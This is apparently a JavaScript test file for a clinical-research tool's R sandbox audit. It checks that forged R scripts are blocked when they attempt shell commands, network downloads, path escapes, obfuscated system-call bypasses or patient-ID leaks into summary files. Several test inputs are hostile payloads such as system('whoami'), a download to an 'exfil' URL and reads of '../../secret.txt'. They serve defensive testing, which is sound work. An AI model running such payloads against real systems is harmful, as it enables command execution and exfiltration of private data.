import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

const tempDir = mkdtempSync(path.join(tmpdir(), 'clinsaber-forge-audit-'));
process.env.CLINSABER_DATA_DIR = tempDir;

const { createDataTable } = await import('../server/baserow.mjs');
const { createProject, saveSource, linkTable } = await import('../server/projects.mjs');
const { auditForgedRCode, dryRunVerifyRCode, forgeArtifact } = await import('../server/forge.mjs');

test.after(() => {
  try { rmSync(tempDir, { recursive: true, force: true }); } catch { /* ignore */ }
});

test('Forge three-stage audit blocks shell/network/path escapes, blocks renamed PHI smuggling in summary.csv, and emits auditCard for clean R skills', async () => {
  const proj = createProject({ name: 'Forge Security Audit Study' });
  const tid = await createDataTable('Private Cohort', ['patient_id', 'arm', 'lvef_pct', 'notes'], [
    { patient_id: 'PHI-PT-9001', arm: 'GDMT', lvef_pct: 48, notes: 'PHI-NOTE-9001 baseline echo' },
    { patient_id: 'PHI-PT-9002', arm: 'GDMT', lvef_pct: 52, notes: 'PHI-NOTE-9002 follow-up echo' },
    { patient_id: 'PHI-PT-9003', arm: 'Control', lvef_pct: 38, notes: 'PHI-NOTE-9003 baseline echo' },
    { patient_id: 'PHI-PT-9004', arm: 'Control', lvef_pct: 41, notes: 'PHI-NOTE-9004 follow-up echo' }
  ]);
  const src = saveSource({ name: 'Schema-Only Private Cohort', tableId: tid, visibility: 'private', privacyMode: 'schema_only' });
  const tbl = await linkTable(proj.id, { name: 'Active HF Table', sourceId: src.id });

  // Stage 1: Static isolation checks block shell, network, filesystem escapes, and obfuscated R bypasses before R runs
  assert.equal(auditForgedRCode('system("whoami")').ok, false);
  assert.equal(auditForgedRCode('download.file("https://example.org/exfil", "out.txt")').ok, false);
  assert.equal(auditForgedRCode('x <- readLines("../../secret.txt")').ok, false);
  assert.equal(auditForgedRCode('x <- "# fake comment"; system("whoami")').ok, false);
  assert.equal(auditForgedRCode('do.call("system", list("whoami"))').ok, false);
  assert.equal(auditForgedRCode('get("system")("whoami")').ok, false);
  assert.equal(auditForgedRCode('eval(parse(text = "system(\'whoami\')"))').ok, false);
  assert.equal(auditForgedRCode('library(httr)').ok, false);
  assert.equal(auditForgedRCode('readLines("\\\\\\\\server\\\\share\\\\phi.csv")').ok, false);
  assert.equal(auditForgedRCode('unlink("cohort.csv")').ok, false);

  await assert.rejects(
    dryRunVerifyRCode(proj.id, { tableId: tbl.id, rCode: 'system("echo unsafe")' }),
    /Forge R 沙箱安全审计拦截/
  );

  // Stage 2: Post-run PHI summary check catches renamed raw patient IDs smuggled into summary.csv
  await assert.rejects(
    dryRunVerifyRCode(proj.id, {
      tableId: tbl.id,
      rCode: 'summary <- data.frame(Stratum = d$patient_id, Val = d$lvef_pct)\nwrite.csv(summary, "summary.csv", row.names=FALSE)'
    }),
    /Forge 隐私门控拦截/
  );

  // Stage 3: Legitimate aggregate R script passes and returns structured auditCard
  const cleanRes = await dryRunVerifyRCode(proj.id, {
    tableId: tbl.id,
    rCode: [
      'g1 <- as.numeric(d$lvef_pct[d$arm == "GDMT"])',
      'g2 <- as.numeric(d$lvef_pct[d$arm == "Control"])',
      'summary <- data.frame(Arm = c("GDMT", "Control"), N = c(length(g1), length(g2)), Mean_LVEF = c(mean(g1), mean(g2)))',
      'write.csv(summary, "summary.csv", row.names=FALSE, fileEncoding="UTF-8")',
      'clinsaber_svg("figure.svg", width=6, height=4); boxplot(lvef_pct ~ arm, data=d); dev.off()'
    ].join('\n')
  });

  assert.equal(cleanRes.verified, true);
  assert.equal(cleanRes.auditCard.runnable, true);
  assert.equal(cleanRes.auditCard.shellAndNetworkIsolated, false);
  assert.equal(cleanRes.auditCard.sandboxContained, false);
  assert.equal(cleanRes.auditCard.staticAuditPassed, true);
  assert.equal(cleanRes.auditCard.phiSafeSummary, true);
  assert.match(String(cleanRes.auditCard.note || ''), /非 OS 级沙箱/);
  assert.equal(cleanRes.auditCard.privacyMode, 'schema_only');
  assert.deepEqual(cleanRes.auditCard.referencedColumns.sort(), ['arm', 'lvef_pct']);

  // Stage 4: Offline forged non-survival template emits valid R syntax and passes schema_only derived.csv PHI gate
  const forgedOffline = await forgeArtifact(proj.id, {
    kind: 'skill',
    name: 'Offline Stratified LVEF Skill',
    goal: 'Compute stratified mean and median LVEF by arm',
    tableId: tbl.id,
    global: false
  }, 'test');
  assert.equal(forgedOffline.verification?.verified, true);
  assert.equal(forgedOffline.verification?.hasDerived, true);
});
